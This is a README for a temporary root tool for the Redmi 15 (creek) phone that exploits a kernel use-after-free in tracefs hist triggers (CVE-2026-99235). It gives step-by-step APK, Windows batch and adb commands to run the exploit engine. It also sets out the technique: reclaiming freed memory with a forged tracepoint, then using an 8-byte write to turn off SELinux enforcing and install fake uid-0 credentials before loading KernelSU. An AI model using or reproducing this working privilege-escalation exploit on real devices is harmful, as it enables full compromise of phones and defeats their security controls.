# Redmi 15 (creek) OS4.0.1.0 Temporary Root (CVE-2026-99235)

[简体中文](USAGE_zh.md) | **English**

Target kernel: `5.15.211-android13-8-00076-gdafddb0e137a-ab16965219` (OS4.0.1.0.XBOMIXM, Qualcomm holi/khaje)
Vulnerability: **CVE-2026-99235** (tracefs hist `field_var` UAF → static_call 8-byte write)
No bootloader unlock, no flashing, no partition changes. **Temporary root — lost on reboot.**

## 0. Android APK (no PC needed, Shizuku over wireless debugging)

1. Install **Shizuku** on the phone and start it via "Wireless debugging" as it asks (fully wireless on Android 11+).
2. Install **`redmi15_root.apk`** (app name "Redmi 15 Root"), open it, allow the Shizuku permission prompt.
3. A manager app must be installed (SukiSU / KernelSU etc., recognised by signing certificate).
   The app auto-selects the built-in `Redmi 15 (creek)-5.15.211-...` profile.
4. Tap "一键提权" and wait (10–90 s). On success it shows uid=0; `su -c id` works.
5. On failure, share the debug log ZIP from the Features page.

APK: `apk/redmi15_root.apk` (3.0 MB, English UI, v1.1.0, package `com.wmdhs.redmi15`, md5 `6b05659bcae62902b7b32fe67b353435`).
Same mechanism as the PC version: the app runs the embedded `mi_redmi15_root` as shell (uid 2000)
through Shizuku (`mkprofile auto` then `run`), and pushes/loads the manager LKM.

## 1. Easiest way: double-click on Windows

1. Enable "Developer options → USB debugging" on the phone, connect via USB, tap Allow.
2. Have adb on the PC (in PATH, or put `adb.exe` next to the scripts).
3. Double-click **`redmi15_root.bat`**:
   - Step 1: `mkprofile auto` leaks the KASLR slide (a few seconds)
   - Step 2: runs the exploit (10–90 s) → gets uid 0 + loads the KernelSU kernel module
   - `ksu: done uid=0 ... enforce=1` means success
4. Then:
   ```bat
   adb shell /system/bin/su -c id
   ```
   If `su` hangs or says not authorized: open KernelSU on the phone → Settings → enable **SuCompat** → try again.

On failure, or just to collect a log: double-click **`redmi15_diag.bat`** and send back the `redmi15_diag` folder.

## 2. Command line (manual)

```bash
adb push mi_redmi15_root redmi15.profile kernelsu-332.ko ksud ksu.apk /data/local/tmp/
adb shell chmod 755 /data/local/tmp/mi_redmi15_root /data/local/tmp/ksud
adb shell chmod 644 /data/local/tmp/redmi15.profile /data/local/tmp/kernelsu-332.ko /data/local/tmp/ksu.apk

# 1) re-leak the slide on every boot (KASLR is re-randomised)
adb shell 'cd /data/local/tmp && \
  EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/redmi15.profile \
  EK_RUNTIME=/data/local/tmp/redmi15.runtime \
  ./mi_redmi15_root mkprofile auto'

# 2) escalate (foreground, live log)
adb shell 'cd /data/local/tmp && \
  EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/redmi15.profile \
  EK_RUNTIME=/data/local/tmp/redmi15.runtime \
  EK_UID0=1 EK_NOGATE=1 EK_FAST=1 \
  EK_KO=/data/local/tmp/kernelsu-332.ko EK_KSUD_SRC=/data/local/tmp/ksud \
  EK_MGR=me.weishu.kernelsu \
  ./mi_redmi15_root run'
```

After success the process parks forever (holding the fake cred page) — **do not kill it**;
closing the terminal or unplugging is fine; a reboot is the only cleanup.

## 3. Files

| File | Description |
|---|---|
| `mi_redmi15_root` | exploit engine (juzi-spin, aarch64 static, CVE-2026-99235 scheme) |
| `redmi15.profile` | per-device profile (all symbols + 14 slide anchors + 286 module-import symbols, derived from boot.img with bootsym) |
| `kernelsu-332.ko` | KernelSU 3.3.2 kernel module (GKI android13-5.15; the engine relinks it to this kernel's vermagic + symbols) |
| `ksud` / `ksu.apk` | KernelSU userspace / manager APK (v3.3.1) |
| `redmi15_root.apk` | Android app (Shizuku; runs on the phone, no PC needed) |
| `redmi15_root.bat` | Windows one-click root |
| `redmi15_diag.bat` | log collector (runs only the safe `mkprofile auto`, no UAF) |

md5:

```
acc3ecde16b5c49f502410b18afe7ac5  mi_redmi15_root
4de9e9513f53940d3c61c28cc07fe28a  redmi15.profile
28832c5aafdfaeb0beae240d1c80b3ff  kernelsu-332.ko
b7b87ee9dc0e57a393a28d88055e06fa  ksud
c8d438ea5948522bfb5911da6ff3d91e  ksu.apk
```

## 4. Why this vulnerability (boot image verification)

`boot.img` (`OS4.0.1.0.XBOMIXM/root_files/boot.img`):

- `ANDROID!` v4, kernel_size = 0x2d70a00 (47,647,232), **uncompressed ARM64 Image**
- Kernel version: `5.15.211-android13-8-00076-gdafddb0e137a-ab16965219`
- vendor_boot cmdline: `mtdoops.fingerprint=creek:13/OS4.0.1.0.XBOMIXM:user` → device `creek`, build `OS4.0.1.0.XBOMIXM`
- Matches `kernel_version` / `pre-device` / `post-build-incremental` in `OS4.0.1.0.XBOMIXM.txt` exactly ✅

The two older exploits are **already fixed** in this kernel (verified by disassembly):

- **CVE-2026-43499** (futex PI, used by 5.10 ghostlock): `remove_waiter` now uses
  `waiter_task = waiter->task` (`ldr x20,[x23,#0x30]` → `pi_lock` 0x884 / `pi_blocked_on` 0x8b0),
  no longer `current`
- **CVE-2026-98260** (exec + POSIX CPU timer, used by Pad 7 6.1): in `begin_new_exec` the
  `posix_cpu_timers_exit/exit_itimers/flush_itimer_signals` cleanup is already moved to right
  after `de_thread()`, before `unshare_files/exec_mmap` (i.e. the acb03d388181 fix)

**CVE-2026-99235** is still present: upstream fix landed in 5.15.224, this is 5.15.211; BTF still
describes `field_var_hist` with the unpatched `{hist_data, cmd}` 16-byte layout, and all 13
relevant structs (`hist_trigger_data` 0x7e8 / event_file 0xe0 / field_var_hists 0x3d8 / ...)
match the 5.15.197 port exactly.

## 5. How it works

1. Create hist H1 on `power/suspend_resume`, and H2 with `onmatch` on `kmem/rss_stat`
2. Delete H1 → frees its `hist_trigger_data` (kmalloc-2048) while H2's `field_var_hist` still points at it
3. Reclaim the slot with a 1600-byte AF_UNIX `SOCK_DGRAM` skb and forge `trace_event_file` /
   `trace_event_call` / `tracepoint`
4. Delete H2 → `tracepoint_probe_unregister` → `tracepoint_update_call` → `__static_call_update`
   → one controlled 8-byte write: `*(u64 *)tp->static_call_key = tp->iterator`
5. Five writes: `ok_to_free_tracepoints=0` → `selinux_state.enforcing=0` → `task->real_cred` /
   `task->cred` → fake cred with uid 0 + full caps → restore enforcing
6. The engine rewrites `kernelsu-332.ko`'s vermagic + relinks it against the profile's 286 imported
   symbols, then `init_module` → `/system/bin/su` (u:r:ksu:s0)

## 6. Sources / license

- Exploit engine: [wmdhs12138/CVE-2026-99235-vivo-5.15.197](https://github.com/wmdhs12138/CVE-2026-99235-vivo-5.15.197)
  (MPL-2.0; upstream `Aoki-Shinshi/CVE-2026-99235`, `Subtle-profound/CVE-2026-99235` ExtractKit)
- `redmi15.profile` generated by `src/helpers/bootsym.c` (host gcc) directly from this `boot.img`
- KernelSU userspace / module / manager: `tiann/KernelSU` v3.3.1 / 3.3.2 (GPL-3.0)
- Local work dir: `/data/redmi15-root/`
